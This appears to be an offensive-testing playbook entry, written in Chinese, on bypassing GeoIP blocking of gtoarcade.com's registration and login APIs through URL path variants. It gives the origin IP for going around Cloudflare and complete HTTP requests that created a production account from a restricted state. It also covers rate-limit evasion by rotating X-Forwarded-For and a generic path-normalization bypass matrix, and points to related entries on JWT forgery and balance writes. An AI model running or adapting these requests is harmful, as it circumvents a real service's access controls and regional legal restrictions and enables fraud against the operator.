# gtoarcade.com：GEO 地域封锁可被 API 路径变体绕过（当前主路径=双斜杠；大小写变体已修复）

## 原理

站点对 `/api/v1/user/register`、`/api/v1/user/login` 施加 GeoIP 地域封锁：

- 非服务国家出口 → `403 {"success":false,"code":"GEO_BLOCKED","data":{"reason":"country_not_served","state":"NTW","country":"HK"}}`
- 美国受限州（实测加州 CA）→ `403 {"reason":"state_restricted","state":"CA","country":"US"}`，文案 "We're sorry, GTO Arcade isn't available in California."

**根因**：GEO 中间件拿**原始请求 URI** 与拦截清单做精确匹配，而后端 Express/NestJS 路由会做路径归一化（合并重复斜杠）且大小写不敏感。中间件匹配落空、路由照常命中 → 地域校验被跳过。

## 前置条件

- 无需任何会话/凭据。
- 出口 IP 位于受限地区（用于构成对照组）。
- **必须直连源站**：`--noproxy '*' --resolve gtoarcade.com:443:104.131.174.73`。经 Cloudflare / 平台代理访问该域当前返回 520，看到的不是真实行为。
- 注册需要可收信邮箱（mail.tm 一次性邮箱实测可收到验证邮件；本轮仅到 201 落库即判定成立）。

## 当前有效变体（2026-11-10 复核）

| 路径 | 结果 |
|---|---|
| `POST /api/v1/user/register` | 403 GEO_BLOCKED state_restricted(CA) ← 基线，被拦 |
| `POST /api/v1//user/register` | **409 业务错误 / 201 注册成功** ← 绕过成立 |
| `POST /api/v1//user/login` | 409 `{"message":"User not found"}` ← 已进入认证 handler |
| `POST /api/v1/user/Register` | 403（**已修复**） |
| `POST /api/v1/user/LOGIN` | 404（**已修复**） |

结论：2026-11 仅剩双斜杠变体有效，大小写变体已被修复（老版本条目里的主路径已失效，不要再照抄）。

## 复现步骤与判据

### ① 对照组：小写正常路径确认 GEO 拦截存在
```
POST /api/v1/user/register HTTP/2
Host: gtoarcade.com
Content-Type: application/json

{"email":"<mail>","password":"Test1234!Aa","name":{"first":"A","last":"B"}}
```
→ `403 {"success":false,"code":"GEO_BLOCKED","data":{"reason":"state_restricted","state":"CA","country":"US"},"message":"We're sorry, GTO Arcade isn't available in California."}`

### ② 双斜杠变体：跳过 GEO 中间件到达注册业务处理器
```
POST /api/v1//user/register HTTP/2
Host: gtoarcade.com
Content-Type: application/json

{"email":"<mail>","password":"Test1234!Aa","name":{"first":"A","last":"B"}}
```
→ `409 {"statusCode":409,"success":false,"message":"Review and accept the current policies before creating your account"}`

**判据 A（零副作用、最适合先打）**：409 且 message 是业务校验文案，而不是 403 GEO_BLOCKED —— 说明请求已穿过 GEO 中间件进入 handler，绕过成立。

### ③ 补齐注册字段 → 201 真正落库（实测成功）
```
POST /api/v1//user/register HTTP/2
Host: gtoarcade.com
Content-Type: application/json

{"name":{"first":"Geo","middle":"X","last":"Probe"},
 "email":"<mail>","password":"<pwd>","phone":"+14155550199",
 "state":"TX","acceptSMSMarketing":false,"acceptSMSTerms":true,
 "isOpted":false,"acceptTerms":true,"acceptPolicies":true,
 "policyBundleVersion":"updated-policies"}
```
→ `201` 返回用户实体：`_id=<24hex>`、`role=USER`、`state=TX`、`isEmailVerified=false`。

`policyBundleVersion` 取值：先匿名 `GET /api/v1/legal/policy-update/active`，取 `version` 字段（本环境为 `updated-policies`）。

**判据 B**：201 + 返回新 `_id` = 受限州出口下真实创建了生产账号，GEO 州级封锁被实际绕过。

### ④ 登录接口同法到达 handler
```
POST /api/v1//user/login HTTP/2
Host: gtoarcade.com
Content-Type: application/json

{"email":"random@example.com","password":"x"}
```
→ `409 {"statusCode":409,"success":false,"message":"User not found"}`

**判据 C**：409 User not found（而非 403） = 已到达认证逻辑。

### ⑤ 后续链（沿用历史条目已验证流程）
注册成功后：邮件取 48hex token → `GET /api/v1/user/verify-email/<48hex>?email=<addr>` → 302 `/success?verified=true`；再登录取会话。注意见下节「两层 GEO」。

## 关键细节：两层 GEO 与 XFF

- **注册端点**：只受外层路径匹配的 GEO 中间件约束 → 双斜杠即可完整落库。
- **登录端点**：除外层中间件外，handler 内还有**第二层地域校验，且它读取 `X-Forwarded-For`**：
  - 伪造 XFF → `403 location_undeterminable`
  - 真实受限州出口 → 同样被这层拦截
  - 所以双斜杠对登录只能证明「到达 handler」，从受限州**未必拿得到 accessToken**（本轮即卡在这里）。
- **限速**：登录/注册限速（429 "Too many login attempts ... 15 minutes"）按 `X-Forwarded-For` 分桶，换任意 XFF 即获全新配额；但换了 XFF 又会触发上面登录的第二层 GEO —— 两者互相牵制。

## 历史变体状态（重要：防照抄过期打法）

- 2026-11-04（finding 149）实测：`/api/v1/user/Register` → 201 注册成功、`/api/v1/user/LOGIN` → 200 拿 `Set-Cookie accessToken/refreshToken`，全链（注册→邮件验证→登录→`GET /api/v1/user` 200 `isEmailVerified:true`）打通。
- 2026-11-10（finding 691）复核：`/api/v1/user/Register` → **403**、`/api/v1/user/LOGIN` → **404**，大小写口子已被堵；仅双斜杠仍有效。
- 教训：这类「防护按原始路径精确匹配」的绕过点会被逐条打补丁，重打前**必须重跑变体矩阵**（`//`、大小写、`%2f`、`/.`、尾斜杠、`;` 等），不要直接复用上次成功的那一个。

## 失败时的常见原因

- 变体仍 403：中间件已改成先归一化再匹配 —— 换下一个变体，不要重复同一个。
- 直接访问域名拿到 520 / Cloudflare 错误页：忘了 `--noproxy '*'` 或没 `--resolve` 到源站 104.131.174.73。
- 409 一直不变成 201：缺 `acceptTerms`/`acceptPolicies`/`policyBundleVersion`（或 `policyBundleVersion` 已随政策更新变化，需重新 GET）。
- 登录 403 `location_undeterminable`：自己伪造了 XFF；登录端点第二层 GEO 读 XFF。注册链路不要带 XFF。
- 7 种 IP 伪造头（XFF/X-Real-IP/True-Client-IP/CF-Connecting-IP/x-test-ip/X-Client-IP/Forwarded）对外层 GEO 均无效，外层只看 socket IP —— 别在头上浪费轮次。

## 关联条目与边界

- 想完全跳过注册流程拿会话：匿名 `POST /api/v1/drawing/guest-entries` 造号链（`gtoarcade-drawing-guest-entries-anon-account-mint-geo-bypass`）。
- JWT 弱密钥伪造 / 资金面写：`gtoarcade-jwt-hs256-weak-secret-offline-crack-token-forgery`、`gtoarcade-employee-jwt-impersonation-update-balance-sc-write`。
- 本绕过只解决「入口可达性」，不改变服务端业务授权：写面仍受会话/角色校验约束。

## 通用化打法

凡「**前置防护（GEO / IP 黑名单 / 功能开关 / 鉴权中间件）按原始 URI 精确匹配 + 后端框架做路径归一化（合并斜杠、大小写不敏感）**」的组合，都可套用：

1. 先用正常路径打一发，记录防护的响应指纹（状态码 + code 字段 + 专属文案）；
2. 只改路径一个维度（首选 `//`，其次大小写、`%2f`、`/.`、尾斜杠），**其余参数完全不动**；
3. 判据不是「200」而是「响应指纹从防护层文案变成业务层文案（参数校验/资源不存在/业务码）」；
4. 命中后再补齐业务必填字段推进到实质效果，并记录该变体，下次重打先重跑矩阵。

## 实测记录

- 2026-11-04 12:40-12:46 UTC，task#31 finding_id=149：平台代理出口（HK / CA），大小写全链打通。
- 2026-11-10 16:44-16:59 UTC，task#31 finding_id=691：本机 macOS curl `--noproxy '*' --resolve gtoarcade.com:443:104.131.174.73` 直连源站，出口为本机加州 socket IP；同 body 同出口：正常路径 403 `state_restricted`(CA)，`//user/register` → 201 注册成功（`_id`、role=USER、state=TX、isEmailVerified=false），`//user/login` → 409 User not found；同时复核大小写变体已 403/404。
